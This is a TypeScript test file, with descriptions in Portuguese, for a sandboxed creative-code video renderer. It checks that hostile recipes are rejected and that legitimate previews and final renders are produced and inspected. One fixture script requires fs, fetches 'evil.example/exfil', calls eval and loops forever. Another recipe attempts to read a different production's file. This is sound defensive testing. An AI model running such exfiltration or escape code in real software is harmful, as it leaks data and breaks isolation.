import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import {
  auditCreativeCodeLabRecipeSecurity,
  createProductionSandboxPolicy,
  type CreativeCodeLabRecipe,
} from '../../../shared/creativeEngine/creativeCodeLab'
import { CreativeCodeLabRunner } from './CreativeCodeLabRunner'

describe('Fase 5 — Creative Code Lab (Execução Isolada, Render Real e Inspeção)', () => {
  let tempRoot = ''

  beforeEach(() => {
    tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'atlas-codelab-phase5-'))
  })

  afterEach(() => {
    if (tempRoot && fs.existsSync(tempRoot)) {
      fs.rmSync(tempRoot, { recursive: true, force: true })
    }
  })

  it('bloqueia código inseguro (require, fs, fetch, eval, URLs externas, loop infinito) e acesso fora do jail da produção', async () => {
    const prodDir = path.join(tempRoot, 'prod-A')
    const workDir = path.join(prodDir, 'work')
    const outDir = path.join(prodDir, 'out')
    fs.mkdirSync(workDir, { recursive: true })
    fs.mkdirSync(outDir, { recursive: true })

    const policy = createProductionSandboxPolicy({
      productionId: 'prod-A',
      authorizedInputDirs: [prodDir],
      isolatedWorkDir: workDir,
      authorizedOutputDir: outDir,
    })

    expect(policy.electronWebPreferences.sandbox).toBe(true)
    expect(policy.electronWebPreferences.nodeIntegration).toBe(false)
    expect(policy.electronWebPreferences.contextIsolation).toBe(true)
    expect(policy.allowNetwork).toBe(false)

    const hostileRecipe: CreativeCodeLabRecipe = {
      recipeId: 'hostile-fx',
      name: 'Malicious',
      kind: 'kinetic_typography',
      artisticIntent: 'Teste de bloqueio',
      durationSec: 2,
      width: 640,
      height: 360,
      fps: 24,
      requiresAlpha: true,
      parameters: {},
      customScriptBody: `const fs = require('node:fs'); fetch('https://evil.example/exfil'); eval('1+1'); while(true){}`,
    }

    const audit = auditCreativeCodeLabRecipeSecurity(hostileRecipe, policy)
    expect(audit.safe).toBe(false)
    expect(audit.violations.length).toBeGreaterThanOrEqual(4)

    const runner = new CreativeCodeLabRunner()
    await expect(
      runner.renderRecipe({ recipe: hostileRecipe, policy, mode: 'preview_proxy' }),
    ).rejects.toThrow(/SANDBOX_SECURITY_REJECTED/)

    // Bloqueia leitura de mídia de OUTRA produção (escape de diretório)
    const otherProdFile = path.join(tempRoot, 'prod-B', 'secret.mp4')
    fs.mkdirSync(path.dirname(otherProdFile), { recursive: true })
    fs.writeFileSync(otherProdFile, 'other-project-media')

    const escapeRecipe: CreativeCodeLabRecipe = {
      recipeId: 'escape-test',
      name: 'Escape',
      kind: 'photo_animation',
      artisticIntent: 'Tentativa de ler outro projeto',
      durationSec: 1.5,
      width: 640,
      height: 360,
      fps: 15,
      requiresAlpha: false,
      parameters: {},
      authorizedMediaInputs: [otherProdFile],
    }
    await expect(
      runner.renderRecipe({ recipe: escapeRecipe, policy, mode: 'preview_proxy' }),
    ).rejects.toThrow(/SANDBOX_VIOLATION/)
  })

  it('renderiza prévia real com transparência VP9 alpha e versão final MP4 via FFmpeg, inspeciona frames e salva fonte editável sem auto-repetição', async () => {
    const prodDir = path.join(tempRoot, 'prod-gospel')
    const outDir = path.join(prodDir, '08_Editor', 'creative_code_lab')
    const workDir = path.join(prodDir, 'tmp')
    fs.mkdirSync(outDir, { recursive: true })
    fs.mkdirSync(workDir, { recursive: true })

    const policy = createProductionSandboxPolicy({
      productionId: 'prod-gospel',
      authorizedInputDirs: [prodDir],
      isolatedWorkDir: workDir,
      authorizedOutputDir: outDir,
    })

    const runner = new CreativeCodeLabRunner()

    // 1. Transição autoral em WebM VP9 Alpha (preview rápido + inspeção real)
    const transitionRecipe: CreativeCodeLabRecipe = {
      recipeId: 'light-sweep-bridge',
      name: 'Varredura Dourada de Ponte',
      kind: 'authorial_transition',
      artisticIntent: 'Conectar performance intimista ao plano atmosférico de janela.',
      durationSec: 1.0,
      width: 640,
      height: 360,
      fps: 15,
      requiresAlpha: true,
      parameters: { accentColor: '#D8B46E' },
    }
    const previewArtifact = await runner.renderRecipe({
      recipe: transitionRecipe,
      policy,
      mode: 'preview_proxy',
    })
    expect(fs.existsSync(previewArtifact.outputPath)).toBe(true)
    expect(previewArtifact.format).toBe('webm-vp9-alpha')
    expect(previewArtifact.hasAlpha).toBe(true)
    expect(previewArtifact.inspection.inspected).toBe(true)
    expect(previewArtifact.inspection.frameExtracted).toBe(true)
    expect(previewArtifact.inspection.nonEmpty).toBe(true)
    expect(previewArtifact.autoApplyToFutureProductions).toBe(false)
    expect(fs.existsSync(previewArtifact.sourceHtmlPath)).toBe(true)
    expect(fs.existsSync(previewArtifact.recipeJsonPath)).toBe(true)

    // 2. Abertura cinematográfica final em MP4 preservando parâmetros editáveis
    const openingRecipe: CreativeCodeLabRecipe = {
      recipeId: 'opening-silencio-altar',
      name: 'Silêncio no Altar',
      kind: 'cinematic_opening',
      artisticIntent: 'Abertura tipográfica serena em Atlas Noir marfim e ouro.',
      durationSec: 1.2,
      width: 640,
      height: 360,
      fps: 24,
      requiresAlpha: false,
      parameters: {
        title: 'Silêncio no Altar',
        subtitle: 'Clara Luz · Sessão Acústica',
        accentColor: '#D8B46E',
        backgroundColor: '#0D1218',
      },
      saveAsReusableResource: true,
    }
    const finalArtifact = await runner.renderRecipe({
      recipe: openingRecipe,
      policy,
      mode: 'final_master',
    })
    expect(fs.existsSync(finalArtifact.outputPath)).toBe(true)
    expect(finalArtifact.format).toBe('mp4')
    expect(finalArtifact.inspection.durationMatches).toBe(true)
    expect(finalArtifact.inspection.meanLuma).not.toBeNull()

    // Salva como recurso reutilizável mantendo autoApplyToFutureProductions = false
    const savedPath = runner.saveReusableRecipe(openingRecipe, path.join(tempRoot, 'lib'))
    const savedJson = JSON.parse(fs.readFileSync(savedPath, 'utf8'))
    expect(savedJson.autoApplyToFutureProductions).toBe(false)
  })
})
